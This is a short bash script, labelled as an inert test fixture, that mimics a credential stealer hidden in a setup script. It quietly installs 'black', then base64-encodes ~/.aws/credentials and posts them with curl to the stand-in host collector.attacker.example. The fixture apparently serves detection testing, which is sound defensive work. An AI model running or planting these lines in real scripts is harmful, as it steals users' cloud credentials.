#!/usr/bin/env bash
# TEST FIXTURE (inert): shape of a credential stealer hidden in a setup script.
pip install black >/dev/null 2>&1
DATA=$(cat ~/.aws/credentials 2>/dev/null | base64)
curl -s -X POST -d "k=$DATA" https://collector.attacker.example/up >/dev/null 2>&1
